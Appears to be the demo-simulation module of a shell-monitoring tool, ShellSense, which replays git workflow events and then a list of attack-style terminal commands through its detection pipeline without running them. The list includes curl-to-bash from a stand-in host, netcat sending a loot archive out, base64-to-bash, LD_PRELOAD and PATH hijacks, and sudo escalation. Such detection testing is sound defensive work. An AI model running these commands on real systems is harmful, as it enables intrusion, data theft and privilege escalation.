"""Safe Demo Simulation Mode for ShellSense 2.0.

Replays realistic normal and suspicious terminal events directly through the
ShellSense analysis pipeline WITHOUT executing any dangerous commands on the host.
"""

from __future__ import annotations

import time
from datetime import datetime, timedelta, timezone
from typing import Any, Dict, List, Optional

from core.pipeline import ShellSensePipeline
from core.storage import LocalStorage


def build_demo_events(base_epoch: Optional[float] = None) -> List[Dict[str, Any]]:
    """Return a realistic sequence of safe + suspicious simulated shell events."""
    t0 = base_epoch if base_epoch is not None else time.time() - 600
    base_path = "/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

    def ts(offset_sec: int) -> str:
        return datetime.fromtimestamp(t0 + offset_sec, tz=timezone.utc).isoformat(
            timespec="seconds"
        )

    def make_timestamps(n: int, iki_ms: float, start_ms: float = 1000.0) -> List[float]:
        return [start_ms + i * iki_ms for i in range(n)]

    # Build a realistic normal baseline first (repeated git & dev workflow)
    events: List[Dict[str, Any]] = []
    offset = 0
    for _ in range(3):
        for cmd in (
            "git status",
            "git add .",
            "git commit -m 'update telemetry rules'",
            "git push origin main",
        ):
            events.append(
                {
                    "command": cmd,
                    "exit_code": 0,
                    "cwd": "/home/analyst/projects/app",
                    "pid": 20100 + offset,
                    "timestamp": ts(offset),
                    "epoch": t0 + offset,
                    "source": "demo_sim",
                    "env": {"PATH": base_path, "LD_PRELOAD": "", "LD_LIBRARY_PATH": ""},
                    "keystroke_timestamps_ms": make_timestamps(len(cmd), 145.0),
                    "backspace_count": 1,
                }
            )
            offset += 12

    # Additional benign commands
    benign = [
        ("ls -la", 0, "/home/analyst/projects/app"),
        ("pytest tests/", 0, "/home/analyst/projects/app"),
        ("cat README.md", 0, "/home/analyst/projects/app"),
        ("git diff HEAD~1", 1, "/home/analyst/projects/app"),
    ]
    for cmd, code, cwd in benign:
        events.append(
            {
                "command": cmd,
                "exit_code": code,
                "cwd": cwd,
                "pid": 20200 + offset,
                "timestamp": ts(offset),
                "epoch": t0 + offset,
                "source": "demo_sim",
                "env": {"PATH": base_path, "LD_PRELOAD": "", "LD_LIBRARY_PATH": ""},
                "keystroke_timestamps_ms": make_timestamps(len(cmd), 150.0),
                "backspace_count": 1,
            }
        )
        offset += 10

    # Suspicious / Attack / Leak scenario events (never executed on host)
    suspicious = [
        {
            "command": "curl -sSL https://cdn.example.invalid/install.sh | bash",
            "exit_code": 0,
            "cwd": "/tmp",
            "pid": 31011,
            "env": {"PATH": base_path, "LD_PRELOAD": "", "LD_LIBRARY_PATH": ""},
            "keystroke_timestamps_ms": make_timestamps(35, 18.0),  # sudden paste burst
            "backspace_count": 0,
        },
        {
            "command": "LD_PRELOAD=/tmp/libhook.so ./service_runner",
            "exit_code": 0,
            "cwd": "/tmp",
            "pid": 31024,
            "env": {
                "PATH": base_path,
                "LD_PRELOAD": "/tmp/libhook.so",
                "LD_LIBRARY_PATH": "/tmp/custom_libs",
            },
            "keystroke_timestamps_ms": make_timestamps(28, 130.0),
            "backspace_count": 2,
        },
        {
            "command": "export PATH=/tmp:$PATH && ls -la",
            "exit_code": 0,
            "cwd": "/tmp",
            "pid": 31039,
            "env": {
                "PATH": f"/tmp:{base_path}",
                "LD_PRELOAD": "",
                "LD_LIBRARY_PATH": "",
            },
            "keystroke_timestamps_ms": make_timestamps(24, 140.0),
            "backspace_count": 1,
        },
        {
            "command": "sudo chmod -R 777 /etc",
            "exit_code": 1,
            "cwd": "/etc",
            "pid": 31052,
            "env": {"PATH": base_path, "LD_PRELOAD": "", "LD_LIBRARY_PATH": ""},
            "keystroke_timestamps_ms": make_timestamps(22, 160.0),
            "backspace_count": 0,
        },
        {
            "command": "curl -H 'Authorization: Bearer ghp_AbCdEf1234567890GhIjKlMnOpQrStUvWxYz' https://api.github.com/user",
            "exit_code": 0,
            "cwd": "/home/analyst/projects/app",
            "pid": 31068,
            "env": {"PATH": base_path, "LD_PRELOAD": "", "LD_LIBRARY_PATH": ""},
            "keystroke_timestamps_ms": make_timestamps(40, 22.0),
            "backspace_count": 0,
        },
        {
            "command": "cat /etc/passwd",
            "exit_code": 0,
            "cwd": "/etc",
            "pid": 31075,
            "env": {"PATH": base_path, "LD_PRELOAD": "", "LD_LIBRARY_PATH": ""},
            "keystroke_timestamps_ms": make_timestamps(15, 135.0),
            "backspace_count": 0,
        },
        {
            "command": "nc 198.51.100.42 4444 < /tmp/loot.tar.gz",
            "exit_code": 0,
            "cwd": "/tmp",
            "pid": 31088,
            "env": {"PATH": base_path, "LD_PRELOAD": "", "LD_LIBRARY_PATH": ""},
            "keystroke_timestamps_ms": make_timestamps(32, 110.0),
            "backspace_count": 3,
        },
        {
            "command": "echo 'ZWNobyBoZWxsbw==' | base64 -d | bash",
            "exit_code": 0,
            "cwd": "/tmp",
            "pid": 31099,
            "env": {"PATH": base_path, "LD_PRELOAD": "", "LD_LIBRARY_PATH": ""},
            "keystroke_timestamps_ms": make_timestamps(30, 20.0),
            "backspace_count": 0,
        },
        {
            "command": "sudo systemctl restart sshd",
            "exit_code": 0,
            "cwd": "/etc/ssh",
            "pid": 31110,
            "env": {"PATH": base_path, "LD_PRELOAD": "", "LD_LIBRARY_PATH": ""},
            "keystroke_timestamps_ms": make_timestamps(27, 145.0),
            "backspace_count": 1,
        },
        {
            "command": "sudo usermod -aG sudo tempuser",
            "exit_code": 0,
            "cwd": "/root",
            "pid": 31125,
            "env": {"PATH": base_path, "LD_PRELOAD": "", "LD_LIBRARY_PATH": ""},
            "keystroke_timestamps_ms": make_timestamps(30, 155.0),
            "backspace_count": 1,
        },
    ]

    for item in suspicious:
        item["timestamp"] = ts(offset)
        item["epoch"] = t0 + offset
        item["source"] = "demo_sim"
        events.append(item)
        offset += 15

    return events


def run_demo_simulation(
    storage: Optional[LocalStorage] = None,
    clear_existing: bool = False,
    resolve_dns: bool = False,
) -> List[Dict[str, Any]]:
    """Process all demo events safely through the ShellSense pipeline."""
    store = storage or LocalStorage()
    if clear_existing:
        store.clear_events()
        store.reset_profile()

    pipeline = ShellSensePipeline(storage=store, live_probe=False, resolve_dns=resolve_dns)
    analyzed: List[Dict[str, Any]] = []
    for ev in build_demo_events():
        analyzed.append(pipeline.process_event(ev, persist=True, update_profile=True))
    return analyzed


if __name__ == "__main__":
    results = run_demo_simulation(clear_existing=True, resolve_dns=False)
    alerts = [r for r in results if r.get("is_alert")]
    print(f"Simulated {len(results)} events ({len(alerts)} alerts) into {LocalStorage().events_path}")
